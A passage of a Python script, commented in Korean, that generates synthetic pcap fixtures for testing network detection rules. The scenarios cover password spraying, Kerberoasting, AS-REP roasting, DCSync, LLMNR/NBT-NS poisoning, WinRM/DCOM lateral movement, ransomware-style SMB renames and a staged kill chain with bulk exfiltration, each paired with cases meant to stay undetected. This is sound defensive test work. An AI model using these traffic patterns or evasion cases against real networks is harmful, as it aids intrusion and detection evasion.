        t = ntlm_smb_login(cap, "10.0.0.140", NTLM_SERVER, "CORP", u, False, t + 1)
    # .141: 12개 계정 모두 성공(터미널 서버 등 정상) -> 미탐
    for u in users:
        t = ntlm_smb_login(cap, "10.0.0.141", NTLM_SERVER, "CORP", u, True, t + 1)
    # .142: 한 계정만 15회 실패(무차별 대입, 스프레이 아님) -> 미탐
    for _ in range(15):
        t = ntlm_smb_login(cap, "10.0.0.142", NTLM_SERVER, "CORP", "administrator", False, t + 1)
    # .143: 6개 계정을 대소문자만 바꿔 2번씩 실패 = 고유 6개 -> 미탐
    for u in users[:6]:
        for v in (u, u.upper()):
            t = ntlm_smb_login(cap, "10.0.0.143", NTLM_SERVER, "corp", v, False, t + 1)
    # .144: 외부 서버 대상 12개 계정 실패 -> 미탐(내부 서버 대상만)
    for u in users:
        t = ntlm_smb_login(cap, "10.0.0.144", "93.184.215.60", "CORP", u, False, t + 1)
    # .145: 예외 출발지(테스트에서 allowlist 등록) 12개 계정 실패 -> 미탐
    for u in users:
        t = ntlm_smb_login(cap, "10.0.0.145", NTLM_SERVER, "CORP", u, False, t + 1)
    cap.tick(t + 60)
    cap.write(os.path.join(out, "ntlm_spray.pcap"))


# --------------------------------------------------------------------------- 17/18 Kerberos

KDC = "10.0.0.10"
REALM = "CORP.EXAMPLE"
KRB_AES256, KRB_RC4 = 18, 23


def asn_int(v):
    n = max(1, (v.bit_length() + 8) // 8)
    return der(0x02, v.to_bytes(n, "big", signed=True))


def ctx(i, body):
    return der(0xa0 + i, body)


def krb_str(sv):
    return der(0x1b, sv.encode())                                       # GeneralString


def krb_time(t):
    return der(0x18, dt.datetime.fromtimestamp(t, dt.timezone.utc).strftime("%Y%m%d%H%M%SZ").encode())


def principal(name_type, *names):
    return der(0x30, ctx(0, asn_int(name_type)) + ctx(1, der(0x30, b"".join(krb_str(n) for n in names))))


def enc_data(etype, cipher, kvno=None):
    body = ctx(0, asn_int(etype))
    if kvno is not None:
        body += ctx(1, asn_int(kvno))
    return der(0x30, body + ctx(2, der(0x04, cipher)))


def krb_ticket(spn, etype):
    return der(0x61, der(0x30, ctx(0, asn_int(5)) + ctx(1, krb_str(REALM)) + ctx(2, principal(2, *spn.split("/")))
                         + ctx(3, enc_data(etype, rand_bytes(64), kvno=2))))


def padata(ptype, value):
    return der(0x30, ctx(1, asn_int(ptype)) + ctx(2, der(0x04, value)))


def kdc_req_body(t, cname=None, sname=("krbtgt", REALM), etypes=(KRB_AES256, 17, KRB_RC4)):
    body = ctx(0, der(0x03, b"\x00\x40\x81\x00\x10"))                  # forwardable·renewable·canonicalize·renewable-ok
    if cname:
        body += ctx(1, principal(1, cname))
    body += ctx(2, krb_str(REALM)) + ctx(3, principal(2, *sname)) + ctx(5, krb_time(t + 36000))
    body += ctx(7, asn_int(RNG.randint(1, 2**31 - 1))) + ctx(8, der(0x30, b"".join(asn_int(e) for e in etypes)))
    return der(0x30, body)


def as_req(t, user, preauth, etypes=(KRB_AES256, 17, KRB_RC4)):
    pa = b""
    if preauth:
        pa = ctx(3, der(0x30, padata(2, enc_data(KRB_AES256, rand_bytes(52)))))   # PA-ENC-TIMESTAMP
    return der(0x6a, der(0x30, ctx(1, asn_int(5)) + ctx(2, asn_int(10)) + pa
                         + ctx(4, kdc_req_body(t, cname=user, etypes=etypes))))


def tgs_req(t, spn, etypes=(KRB_AES256, 17, KRB_RC4)):
    authn = enc_data(KRB_AES256, rand_bytes(96))
    ap_req = der(0x6e, der(0x30, ctx(0, asn_int(5)) + ctx(1, asn_int(14)) + ctx(2, der(0x03, b"\x00\x00\x00\x00\x00"))
                           + ctx(3, krb_ticket("krbtgt/" + REALM, KRB_AES256)) + ctx(4, authn)))
    pa = ctx(3, der(0x30, padata(1, ap_req)))                                       # PA-TGS-REQ
    return der(0x6c, der(0x30, ctx(1, asn_int(5)) + ctx(2, asn_int(12)) + pa
                         + ctx(4, kdc_req_body(t, sname=tuple(spn.split("/")), etypes=etypes))))


def kdc_rep(app, msg_type, user, spn, ticket_etype, enc_etype):
    return der(app, der(0x30, ctx(0, asn_int(5)) + ctx(1, asn_int(msg_type)) + ctx(3, krb_str(REALM))
                        + ctx(4, principal(1, user)) + ctx(5, krb_ticket(spn, ticket_etype))
                        + ctx(6, enc_data(enc_etype, rand_bytes(120), kvno=3))))


def krb_error(t, code, user=None, sname=("krbtgt", REALM)):
    body = ctx(0, asn_int(5)) + ctx(1, asn_int(30)) + ctx(4, krb_time(t)) + ctx(5, asn_int(0)) + ctx(6, asn_int(code))
    if user:
        body += ctx(7, krb_str(REALM)) + ctx(8, principal(1, user))
    body += ctx(9, krb_str(REALM)) + ctx(10, principal(2, *sname))
    return der(0x7e, der(0x30, body))


def krb_udp(cap, client, req, rep, t):
    sport = RNG.randint(49152, 65000)
    cap.add(cap.l3(client, KDC) / UDP(sport=sport, dport=88) / Raw(req), t)
    cap.add(cap.l3(KDC, client) / UDP(sport=88, dport=sport) / Raw(rep), t + 0.003)
    return t + 0.01


def krb_logon_fail(cap, client, user, code, t):
    return krb_udp(cap, client, as_req(t, user, True), krb_error(t, code, user), t)


def krb_logon_ok(cap, client, user, t):
    """정상 Windows 로그온: 사전인증 없는 AS-REQ -> PREAUTH_REQUIRED(25) -> 사전인증 AS-REQ -> AS-REP(AES)."""
    t = krb_udp(cap, client, as_req(t, user, False), krb_error(t, 25, user), t)
    return krb_udp(cap, client, as_req(t, user, True),
                   kdc_rep(0x6b, 11, user, "krbtgt/" + REALM, KRB_AES256, KRB_AES256), t + 0.01)


def krb_asrep_nopreauth(cap, client, user, enc_etype, t):
    return krb_udp(cap, client, as_req(t, user, False, etypes=(enc_etype,)),
                   kdc_rep(0x6b, 11, user, "krbtgt/" + REALM, KRB_AES256, enc_etype), t)


def krb_service_ticket(cap, client, user, spn, etype, t):
    return krb_udp(cap, client, tgs_req(t, spn, etypes=(etype,) if etype == KRB_RC4 else (KRB_AES256, 17, KRB_RC4)),
                   kdc_rep(0x6d, 13, user, spn, etype, KRB_AES256), t)


def gen_kerberos(out):
    cap = Capture()
    t = T0
    users = ["user%02d" % i for i in range(1, 13)]
    spns = ["MSSQLSvc/db%02d.corp.example:1433" % i for i in range(1, 7)]
    # 17 스프레이
    for u in users:                                               # .150: 12개 계정 사전인증 실패 -> 스프레이
        t = krb_logon_fail(cap, "10.0.0.150", u, 24, t + 1)
    for u in users:                                               # .151: 12개 계정 정상 로그온 -> 미탐
        t = krb_logon_ok(cap, "10.0.0.151", u, t + 1)
    for _ in range(25):                                           # .152: 1개 계정 25회 실패 -> 무차별 대입
        t = krb_logon_fail(cap, "10.0.0.152", "administrator", 24, t + 1)
    for u in users:                                               # .153: 예외 출발지 12개 실패 -> 미탐
        t = krb_logon_fail(cap, "10.0.0.153", u, 24, t + 1)
    for i, u in enumerate(users):                                 # .159: 없는 계정·실패 섞어 12개 -> 스프레이
        t = krb_logon_fail(cap, "10.0.0.159", "x" + u, 6 if i % 2 else 24, t + 1)
    # 18 AS-REP Roasting
    for u in ("svc_backup", "svc_legacy", "svc_scan"):            # .154: 사전인증 없이 RC4 AS-REP 3건 -> 계정마다 탐지
        t = krb_asrep_nopreauth(cap, "10.0.0.154", u, KRB_RC4, t + 1)
    t = krb_asrep_nopreauth(cap, "10.0.0.155", "svc_nopreauth_aes", KRB_AES256, t + 1)   # .155: AES -> 미탐
    # 18 Kerberoasting
    for spn in spns:                                              # .156: 6개 SPN RC4 티켓 -> 탐지
        t = krb_service_ticket(cap, "10.0.0.156", "user01", spn, KRB_RC4, t + 1)
    for spn in spns:                                              # .157: 6개 SPN AES 티켓 -> 미탐
        t = krb_service_ticket(cap, "10.0.0.157", "user02", spn, KRB_AES256, t + 1)
    for spn in spns[:2]:                                          # .158: RC4 레거시 서비스 2개 -> 미탐
        t = krb_service_ticket(cap, "10.0.0.158", "user03", spn, KRB_RC4, t + 1)
    cap.tick(t + 60)
    cap.write(os.path.join(out, "kerberos.pcap"))


# --------------------------------------------------------------------------- 19 외부향 SMB / NTLM

def tcp_established(cap, src, dst, dport, t):
    s = Tcp(cap, src, dst, dport)
    t = s.handshake(t)
    return s.close(t + 0.05)


def gen_outbound_smb(out):
    cap = Capture()
    t = T0
    # .160: 외부 445 연결 + NTLM 인증(강제 인증으로 해시 유출) -> Outbound_SMB + NTLM_Credential_Leak
    t = ntlm_smb_login(cap, "10.0.0.160", "93.184.215.70", "CORP", "kim.jh", False, t + 1)
    # .161: 외부 445 SYN 이 경계에서 막힘(RST) -> 미탐
    t = Tcp(cap, "10.0.0.161", "93.184.215.71", 445).rejected(t + 1)
    # .162: 내부 파일 서버 445 + NTLM -> 미탐
    t = ntlm_smb_login(cap, "10.0.0.162", NTLM_SERVER, "CORP", "lee.sm", True, t + 1)
    # .163: 외부 139 연결만(인증 없음) -> Outbound_SMB 만
    t = tcp_established(cap, "10.0.0.163", "93.184.215.72", 139, t + 1)
    # .164: 허용한 외부 SMB 서버(테스트에서 allowed_dsts 등록) + NTLM -> 미탐
    t = ntlm_smb_login(cap, "10.0.0.164", "93.184.215.73", "CORP", "park.ys", True, t + 1)
    cap.tick(t + 60)
    cap.write(os.path.join(out, "outbound_smb.pcap"))


# --------------------------------------------------------------------------- 20 WinRM / DCOM

ISYSTEMACTIVATOR = "000001a0-0000-0000-c000-000000000046"
IOXID_RESOLVER = "99fcfec4-5260-101b-bbcb-00aa0021347a"
NDR_SYNTAX = "8a885d04-1ceb-11c9-9fe8-08002b104860"


def dce_hdr(ptype, body, call_id):
    return struct.pack("<BBBB4sHHI", 5, 0, ptype, 0x03, b"\x10\x00\x00\x00", 16 + len(body), 0, call_id) + body


def dce_syntax(u, major=0, minor=0):
    return uuidlib.UUID(u).bytes_le + struct.pack("<HH", major, minor)


def dce_bind(iface, call_id=1):
    ctxs = struct.pack("<BBH", 1, 0, 0) + struct.pack("<HBB", 0, 1, 0) + dce_syntax(iface) + dce_syntax(NDR_SYNTAX, 2)
    return dce_hdr(11, struct.pack("<HHI", 4280, 4280, 0) + ctxs, call_id)


def dce_bind_ack(call_id=1):
    sec = b"135\x00"
    body = struct.pack("<HHIH", 4280, 4280, 0x1234, len(sec)) + sec
    body += b"\x00" * ((-(16 + len(body))) % 4)
    body += struct.pack("<BBH", 1, 0, 0) + struct.pack("<HH", 0, 0) + dce_syntax(NDR_SYNTAX, 2)
    return dce_hdr(12, body, call_id)


def dce_request(opnum, stub, call_id=2):
    return dce_hdr(0, struct.pack("<IHH", len(stub), 0, opnum) + stub, call_id)


def dce_response(stub, call_id=2):
    return dce_hdr(2, struct.pack("<IHBB", len(stub), 0, 0, 0) + stub, call_id)


def dcom_call(cap, src, dst, iface, opnum, t, dport=135):
    s = Tcp(cap, src, dst, dport)
    t = s.handshake(t)
    t = s.client_send(dce_bind(iface), t)
    t = s.server_send(dce_bind_ack(), t + 0.002)
    t = s.client_send(dce_request(opnum, rand_bytes(120)), t + 0.002)
    t = s.server_send(dce_response(rand_bytes(80)), t + 0.01)
    return s.close(t + 0.01)


def winrm_session(cap, src, dst, t, dport=5985):
    s = Tcp(cap, src, dst, dport)
    t = s.handshake(t)
    if dport == 5985:
        body = b"<s:Envelope>" + rand_bytes(200).hex().encode() + b"</s:Envelope>"
        t = s.client_send(b"POST /wsman HTTP/1.1\r\nHost: %s:5985\r\nContent-Type: application/soap+xml;charset=UTF-8\r\n"
                          b"Content-Length: %d\r\n\r\n" % (dst.encode(), len(body)) + body, t)
        t = s.server_send(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok", t + 0.01)
    else:
        t = s.client_send(rand_bytes(300), t)
        t = s.server_send(rand_bytes(600), t + 0.01)
    return s.close(t + 0.01)


def gen_winrm_dcom(out):
    cap = Capture()
    t = T0
    targets = ["10.0.20.%d" % i for i in range(11, 15)]
    for i, dst in enumerate(targets):                        # .170: WinRM 4대(5985·5986 섞어) -> 탐지
        t = winrm_session(cap, "10.0.0.170", dst, t + 2, 5985 if i % 2 == 0 else 5986)
    for dst in targets[:2]:                                  # .171: WinRM 2대 -> 미탐(임계 3)
        t = winrm_session(cap, "10.0.0.171", dst, t + 2)
    for dst in targets:                                      # .172: 관리 서버(예외) WinRM 4대 -> 미탐
        t = winrm_session(cap, "10.0.0.172", dst, t + 2)
    for dst in targets:                                      # .173: DCOM RemoteCreateInstance 4대 -> 탐지
        t = dcom_call(cap, "10.0.0.173", dst, ISYSTEMACTIVATOR, 4, t + 2)
    for dst in targets:                                      # .174: 135 포트 다른 인터페이스(IOXIDResolver) 4대 -> 미탐
        t = dcom_call(cap, "10.0.0.174", dst, IOXID_RESOLVER, 5, t + 2)
    for dst in targets:                                      # .175: ISystemActivator 의 다른 opnum(3) 4대 -> 미탐
        t = dcom_call(cap, "10.0.0.175", dst, ISYSTEMACTIVATOR, 3, t + 2)
    cap.tick(T0 + 900)                                       # 5분 epoch 종료
    cap.write(os.path.join(out, "winrm_dcom.pcap"))


# --------------------------------------------------------------------------- 21 랜섬웨어성 SMB

FILE_SERVER = "10.0.0.6"


class Smb2Session:
    """하나의 TCP 연결 위 SMB2 세션(트리 연결 후 파일 열기·이름 바꾸기·만들기)."""

    def __init__(self, cap, src, dst, share, t):
        self.s = Tcp(cap, src, dst, 445)
        self.t = self.s.handshake(t)
        self.mid, self.tid, self.sid = 1, 0, RNG.randint(1, 2**40)
        path = ("\\\\%s\\%s" % (dst, share)).encode("utf-16-le")
        self._xchg(3, struct.pack("<HHHH", 9, 0, 64 + 8, len(path)) + path,
                   struct.pack("<HBxIII", 16, 1, 0, 0, 0x001F01FF), new_tid=1)

    def _hdr(self, cmd, status=0, response=False):
        return (b"\xfeSMB" + struct.pack("<HHIHHII", 64, 1, status, cmd, 1, 1 if response else 0, 0)
                + struct.pack("<QII", self.mid, 0xFEFF, self.tid) + struct.pack("<Q", self.sid) + b"\x00" * 16)

    def _xchg(self, cmd, req_body, rep_body, new_tid=None):
        self.t = self.s.client_send(nbss(self._hdr(cmd) + req_body), self.t + 0.001)
        if new_tid is not None:
            self.tid = new_tid
        self.t = self.s.server_send(nbss(self._hdr(cmd, response=True) + rep_body), self.t + 0.001)
        self.mid += 1

    def create(self, name, disposition=1):
        n = name.encode("utf-16-le")
        req = (struct.pack("<HBBI", 57, 0, 0, 2) + b"\x00" * 16
               + struct.pack("<IIIII", 0x00130197, 0, 7, disposition, 0x40)
               + struct.pack("<HHII", 64 + 56, len(n), 0, 0) + n)
        fid = (RNG.getrandbits(64), RNG.getrandbits(64))
        ft = 133000000000000000
        rep = (struct.pack("<HBBI", 89, 0, 0, 1 if disposition == 1 else 2) + struct.pack("<QQQQ", ft, ft, ft, ft)
               + struct.pack("<QQII", 4096, 1234, 0x20, 0) + struct.pack("<QQ", *fid) + struct.pack("<II", 0, 0))
        self._xchg(5, req, rep)
        return fid

    def rename(self, fid, new_name):
        n = new_name.encode("utf-16-le")
        buf = struct.pack("<B7xQI", 0, 0, len(n)) + n
        req = struct.pack("<HBBIHHI", 33, 1, 0x0a, len(buf), 64 + 32, 0, 0) + struct.pack("<QQ", *fid) + buf
        self._xchg(0x11, req, struct.pack("<H", 2))

    def close(self):
        return self.s.close(self.t + 0.01)


def gen_smb_ransomware(out):
    cap = Capture()
    t = T0
    dirs = ["finance", "hr", "sales", "legal", "it", "ops"]
    # .180: 40개 파일을 .lockd 로 이름 변경 + 6개 폴더에 랜섬 노트 -> 탐지
    s = Smb2Session(cap, "10.0.0.180", FILE_SERVER, "data", t + 1)
    for i in range(40):
        name = "%s\\report_%02d.docx" % (dirs[i % 6], i)
        s.rename(s.create(name), name + ".lockd")
    for d in dirs:
        s.create("%s\\README_DECRYPT_FILES.txt" % d, disposition=2)
    t = s.close()
    # .181: 40개 파일 이름만 변경(확장자 유지) -> 미탐
    s = Smb2Session(cap, "10.0.0.181", FILE_SERVER, "data", t + 1)
    for i in range(40):
        name = "%s\\memo_%02d.docx" % (dirs[i % 6], i)
        s.rename(s.create(name), name.replace(".docx", "_v2.docx"))
    t = s.close()
    # .182: Office 저장 패턴 20회(원본 -> ~WRL.tmp, ~WRD.tmp -> 원본) -> 미탐
    s = Smb2Session(cap, "10.0.0.182", FILE_SERVER, "data", t + 1)
    for i in range(20):
        name = "sales\\plan_%02d.xlsx" % i
        s.rename(s.create(name), "sales\\~WRL%04d.tmp" % i)
        s.rename(s.create("sales\\~WRD%04d.tmp" % i), name)
    t = s.close()
    # .183: 백업 서버(예외) 40개 확장자 변경 -> 미탐
    s = Smb2Session(cap, "10.0.0.183", FILE_SERVER, "data", t + 1)
    for i in range(40):
        name = "it\\log_%02d.txt" % i
        s.rename(s.create(name), name + ".bak")
    t = s.close()
    # .184: 랜섬 노트만 6개 폴더 -> 탐지 / .185: 일반 readme.txt 6개 폴더 -> 미탐
    s = Smb2Session(cap, "10.0.0.184", FILE_SERVER, "data", t + 1)
    for d in dirs:
        s.create("%s\\HOW_TO_RESTORE_FILES.html" % d, disposition=2)
    t = s.close()
    s = Smb2Session(cap, "10.0.0.185", FILE_SERVER, "data", t + 1)
    for d in dirs:
        s.create("%s\\readme.txt" % d, disposition=2)
    t = s.close()
    cap.tick(t + 120)
    cap.write(os.path.join(out, "smb_ransomware.pcap"))


# --------------------------------------------------------------------------- 22 LLMNR / NBT-NS / mDNS 포이즈닝

def netbios_encode(name, suffix=0x20):
    raw = name.upper().ljust(15)[:15].encode() + bytes([suffix])
    return b"".join(bytes([0x41 + (b >> 4), 0x41 + (b & 0x0F)]) for b in raw)


def nbns_packet(tid, flags, name, answer_ip=None):
    qname = b"\x20" + netbios_encode(name) + b"\x00"
    if answer_ip is None:                                   # 질의: QD 1
        return struct.pack(">HHHHHH", tid, flags, 1, 0, 0, 0) + qname + struct.pack(">HH", 32, 1)
    rdata = struct.pack(">H", 0) + bytes(int(x) for x in answer_ip.split("."))
    return (struct.pack(">HHHHHH", tid, flags, 0, 1, 0, 0) + qname
            + struct.pack(">HHIH", 32, 1, 300, len(rdata)) + rdata)   # 응답: 질문 없이 NB 레코드


def nbns_exchange(cap, querier, responder, name, t):
    tid = RNG.randint(1, 65535)
    cap.add(cap.l3(querier, "10.0.0.255") / UDP(sport=137, dport=137) / Raw(nbns_packet(tid, 0x0110, name)), t)
    cap.add(cap.l3(responder, querier) / UDP(sport=137, dport=137)
            / Raw(nbns_packet(tid, 0x8500, name, answer_ip=responder)), t + 0.002)
    return t + 0.01


def llmnr_exchange(cap, querier, responder, name, t):
    tid = RNG.randint(1, 65535)
    sport = RNG.randint(49152, 65000)
    q = DNS(id=tid, qd=DNSQR(qname=name, qtype="A"))
    cap.add(cap.l3(querier, "224.0.0.252") / UDP(sport=sport, dport=5355) / q, t)
    r = DNS(id=tid, qr=1, qd=DNSQR(qname=name, qtype="A"), an=DNSRR(rrname=name, type="A", ttl=30, rdata=responder))
    cap.add(cap.l3(responder, querier) / UDP(sport=5355, dport=sport) / r, t + 0.002)
    return t + 0.01


def mdns_announce(cap, responder, an, t):
    cap.add(cap.l3(responder, "224.0.0.251") / UDP(sport=5353, dport=5353) / DNS(id=0, qr=1, aa=1, qd=[], an=an), t)
    return t + 0.01


def gen_name_poisoning(out):
    cap = Capture()
    t = T0
    # .190: Responder — LLMNR 3개 이름 + NBNS 3개 이름에 모두 자기 주소로 응답 -> 탐지
    for querier, name in (("10.0.0.201", "fileserv01"), ("10.0.0.202", "printsrv"), ("10.0.0.203", "wpad")):
        t = llmnr_exchange(cap, querier, "10.0.0.190", name, t + 1)
    for name in ("FILESHARE", "SQLDB", "BACKUPSRV"):
        t = nbns_exchange(cap, "10.0.0.204", "10.0.0.190", name, t + 1)
    # .191: mDNS 프린터 — 자기 이름 A 10회 + 서비스 PTR 10종 -> 미탐
    for i in range(10):
        t = mdns_announce(cap, "10.0.0.191", DNSRR(rrname="printer-3f.local", type="A", ttl=120, rdata="10.0.0.191"), t + 1)
        t = mdns_announce(cap, "10.0.0.191", DNSRR(rrname="_svc%02d._tcp.local" % i, type="PTR", ttl=4500,
                                                  rdata="printer-3f._svc%02d._tcp.local" % i), t + 0.5)
    # .192: 정상 LLMNR host — 5대가 물은 자기 이름(ws-192)에만 응답 -> 미탐
    for i in range(5):
        t = llmnr_exchange(cap, "10.0.0.%d" % (205 + i), "10.0.0.192", "ws-192", t + 1)
    # .193: WINS 서버(예외) — NBNS 8개 이름 응답 -> 미탐
    for i in range(8):
        t = nbns_exchange(cap, "10.0.0.204", "10.0.0.193", "HOST%02d" % i, t + 1)
    cap.tick(t + 60)
    cap.write(os.path.join(out, "name_poisoning.pcap"))


# --------------------------------------------------------------------------- 23 DCSync

DRSUAPI = "e3514235-4b06-11d1-ab04-00c04fc2dcd2"


def krb_as_ok_to(cap, client, kdc, user, t):
    """임의 KDC 와의 사전인증 AS 교환(성공). DC 자동 학습용."""
    sport = RNG.randint(49152, 65000)
    cap.add(cap.l3(client, kdc) / UDP(sport=sport, dport=88) / Raw(as_req(t, user, True)), t)
    cap.add(cap.l3(kdc, client) / UDP(sport=88, dport=sport)
            / Raw(kdc_rep(0x6b, 11, user, "krbtgt/" + REALM, KRB_AES256, KRB_AES256)), t + 0.003)
    return t + 0.01


def gen_dcsync(out):
    cap = Capture()
    t = T0
    # DC 학습: 10.0.0.10, 10.0.0.11 이 Kerberos 응답
    t = krb_as_ok_to(cap, "10.0.0.220", KDC, "user01", t + 1)
    t = krb_as_ok_to(cap, "10.0.0.220", "10.0.0.11", "user02", t + 1)
    # .210: 일반 host 가 DC 에 DRSGetNCChanges (동적 포트) -> 탐지
    t = dcom_call(cap, "10.0.0.210", KDC, DRSUAPI, 3, t + 1, dport=49667)
    # 10.0.0.11: 학습된 DC 간 복제 -> 미탐
    t = dcom_call(cap, "10.0.0.11", KDC, DRSUAPI, 3, t + 1, dport=49667)
    # 10.0.0.12: 설정 목록의 DC(테스트 redef) -> 미탐
    t = dcom_call(cap, "10.0.0.12", KDC, DRSUAPI, 3, t + 1, dport=49667)
    # .211: DRSCrackNames(opnum 12) — 관리 도구의 이름 변환 -> 미탐
    t = dcom_call(cap, "10.0.0.211", KDC, DRSUAPI, 12, t + 1, dport=49667)
    # .212: Azure AD Connect(예외) DRSGetNCChanges -> 미탐
    t = dcom_call(cap, "10.0.0.212", KDC, DRSUAPI, 3, t + 1, dport=49667)
    cap.tick(t + 60)
    cap.write(os.path.join(out, "dcsync.pcap"))


# --------------------------------------------------------------------------- 24 비표준 포트 / 장기 연결

def ssh_str(b):
    return struct.pack(">I", len(b)) + b


def ssh_pkt(payload):
    pad = 8 - ((len(payload) + 5) % 8)
    if pad < 4:
        pad += 8
    return struct.pack(">IB", len(payload) + pad + 1, pad) + payload + b"\x00" * pad


def ssh_kexinit():
    lists = [b"curve25519-sha256", b"ssh-ed25519", b"aes128-ctr", b"aes128-ctr", b"hmac-sha2-256",
             b"hmac-sha2-256", b"none", b"none", b"", b""]
    return ssh_pkt(bytes([20]) + rand_bytes(16) + b"".join(ssh_str(x) for x in lists) + b"\x00" + b"\x00" * 4)


def ssh_kex_session(cap, src, dst, t, dport=22):
    """버전 교환 -> KEXINIT -> ECDH(curve25519) -> NEWKEYS 까지 진행하는 SSH 세션.
    Zeek SSH 분석기는 NEWKEYS 에서 프로토콜을 확인(analyzer_confirmation)한다."""
    s = Tcp(cap, src, dst, dport)
    t = s.handshake(t)
    t = s.server_send(b"SSH-2.0-OpenSSH_9.6\r\n", t + 0.01)
    t = s.client_send(b"SSH-2.0-OpenSSH_9.6\r\n", t + 0.01)
    t = s.client_send(ssh_kexinit(), t + 0.01)
    t = s.server_send(ssh_kexinit(), t + 0.01)
    t = s.client_send(ssh_pkt(bytes([30]) + ssh_str(rand_bytes(32))), t + 0.01)
    hostkey = ssh_str(b"ssh-ed25519") + ssh_str(rand_bytes(32))
    sig = ssh_str(b"ssh-ed25519") + ssh_str(rand_bytes(64))
    t = s.server_send(ssh_pkt(bytes([31]) + ssh_str(hostkey) + ssh_str(rand_bytes(32)) + ssh_str(sig))
                      + ssh_pkt(bytes([21])), t + 0.01)
    t = s.client_send(ssh_pkt(bytes([21])) + rand_bytes(96), t + 0.01)
    t = s.server_send(rand_bytes(160), t + 0.02)
    return s.close(t + 0.1)


def long_session(cap, src, dst, dport, t, minutes):
    """minutes 분 동안 60초마다 양방향 소량 데이터(keepalive)가 오가는 TCP 연결."""
    s = Tcp(cap, src, dst, dport)
    t = s.handshake(t)
    for _ in range(minutes):
        t = s.client_send(rand_bytes(64), t + 60)
        t = s.server_send(rand_bytes(48), t + 0.05)
    return s.close(t + 1)


def gen_nonstd_port(out):
    cap = Capture()
    t = T0
    # 비표준 포트: HTTP 8081(.230), TLS 4444(.230), SSH 2222(.230) -> 각각 탐지
    t = http_get(cap, "10.0.0.230", "93.184.215.80", "update.example.net", t + 1, dport=8081)
    t = tls_session(cap, "10.0.0.230", "93.184.215.81", t + 1, sni="cdn.example.net", dport=4444)
    t = ssh_kex_session(cap, "10.0.0.230", "93.184.215.82", t + 1, dport=2222)
    # .231: 표준 포트 HTTP 80 / TLS 443 / SSH 22 -> 미탐
    t = http_get(cap, "10.0.0.231", "93.184.215.83", "www.example.net", t + 1)
    t = tls_session(cap, "10.0.0.231", "93.184.215.83", t + 1, sni="www.example.net")
    t = ssh_kex_session(cap, "10.0.0.231", "93.184.215.83", t + 1)
    # .235: 내부 서버의 HTTP 8081 -> 미탐 / .236: 허용한 외부 서비스 HTTP 8081 -> 미탐
    t = http_get(cap, "10.0.0.235", "10.0.30.5", "intranet.example", t + 1, dport=8081)
    t = http_get(cap, "10.0.0.236", "93.184.215.84", "partner.example", t + 1, dport=8081)
    # 장기 연결(테스트 기준 10분): .232 외부 12분 -> 탐지, .233 외부 5분 -> 미탐, .234 내부 12분 -> 미탐
    long_session(cap, "10.0.0.232", "93.184.215.85", 443, t + 1, 12)
    long_session(cap, "10.0.0.233", "93.184.215.86", 443, t + 2, 5)
    t = long_session(cap, "10.0.0.234", "10.0.30.6", 443, t + 3, 12)
    cap.tick(t + 60)
    cap.write(os.path.join(out, "nonstd_port.pcap"))


# --------------------------------------------------------------------------- 상관: 5단계 체인(정찰 -> DGA -> C2 -> 확산 -> 유출)

def gen_chain_full(out):
    """실제 룰을 끝까지 돌려 kill-chain 5단계를 만든다(T = pcap 시작 기준 초).

    A(.240): 포트 스캔(T1, Port_Scan 즉시) -> DGA NXDOMAIN 60건(T20~140, 10분 창 끝 T~601 DGA_Domain)
             -> HTTP 비커닝(T420 시작, 12번째 콜백 T~750 HTTP_Beaconing)
             -> .241/.242 ADMIN$ 접근(T800, 1분 창 끝 T~841 SMB_Admin_Share, 피해 host 2대)
    피해 .241(T900)/.242(T950) 외부 60MB 업로드 -> Exfil_Large_Transfer(10) + Exfil_Volume_Aggregate(14)
                                   -> 5단계 체인 4갈래(피해 host 2 x 유출 룰 2)
    비교군: B(.245) 비커닝 후 스캔(순서 반대), C(.246) 스캔 후 1시간 넘어 비커닝(창 초과),
            D(.247) 확산 없이 업로드만 -> 상관 없음
    """
    mb = 1024 * 1024
    cap = Capture()
    a, b, c, d = "10.0.0.240", "10.0.0.245", "10.0.0.246", "10.0.0.247"
    v1, v2 = "10.0.0.241", "10.0.0.242"
    port_scan(cap, a, "10.0.0.9", range(2000, 2030), T0 + 1)
    port_scan(cap, c, "10.0.0.9", range(3000, 3030), T0 + 5)
    for i in range(60):
        dns_exchange(cap, a, rand_label(30) + ".com", 3, T0 + 20 + i * 2)
    beacon(cap, b, "93.184.215.91", "cdn.chain-b.net", T0 + 30, [30] * 13)
    beacon(cap, a, "93.184.215.90", "update.chain-a.net", T0 + 420, [30] * 13)
    smb_tree_connect(cap, a, v1, "ADMIN$", T0 + 800)
    smb_tree_connect(cap, a, v2, "C$", T0 + 802)
    port_scan(cap, b, "10.0.0.9", range(4000, 4030), T0 + 900)
    bulk_upload(cap, v1, "93.184.215.92", 443, 60 * mb, T0 + 900)
    bulk_upload(cap, v2, "93.184.215.93", 443, 60 * mb, T0 + 950)
    bulk_upload(cap, d, "93.184.215.94", 443, 60 * mb, T0 + 1000)
    beacon(cap, c, "93.184.215.95", "cdn.chain-c.net", T0 + 3700, [30] * 13)
    cap.tick(T0 + 4200)
    cap.write(os.path.join(out, "chain_full.pcap"))


# --------------------------------------------------------------------------- 상관: 8단계 체인(정찰 -> C2 -> 자격증명 -> 도메인 장악 -> 확산 -> 유출 -> 영향)

def gen_chain_ext(out):
    """단계 묶음 전이로 kill-chain 8단계를 만든다(T = pcap 시작 기준 초, 실제 룰로 끝까지).

    A(.250): 포트 스캔(T1) -> DGA NXDOMAIN 60건(T20~140, ~T601 DGA_Domain)
             -> HTTP 비커닝(T420~, ~T750) -> Kerberoasting RC4 SPN 6개(T800)
             -> DCSync(T850, 동적 포트 DRSUAPI) -> WinRM .251/.252/.253(T910, 5분 창 끝 ~T1201)
    피해 .251: 외부 60MB 업로드(T1250, 10·14) -> 파일 서버 40개 .lockd 이름 변경(T1300, 21)
    비교군: .254 Kerberoasting 만, .255 랜섬웨어 SMB 만 -> 상관 없음
    """
    mb = 1024 * 1024
    cap = Capture()
    a, v1, v2, v3 = "10.0.0.250", "10.0.0.251", "10.0.0.252", "10.0.0.253"
    spns = ["MSSQLSvc/sql%02d.corp.example:1433" % i for i in range(1, 7)]
    port_scan(cap, a, "10.0.0.9", range(5000, 5030), T0 + 1)
    for i in range(60):
        dns_exchange(cap, a, rand_label(30) + ".com", 3, T0 + 20 + i * 2)
    t = T0 + 100
    for spn in spns:                                          # 비교군 .254: Kerberoasting 만
        t = krb_service_ticket(cap, "10.0.0.254", "user09", spn, KRB_RC4, t + 1)
    s = Smb2Session(cap, "10.0.0.255", FILE_SERVER, "data", T0 + 200)   # 비교군 .255: 랜섬웨어 만
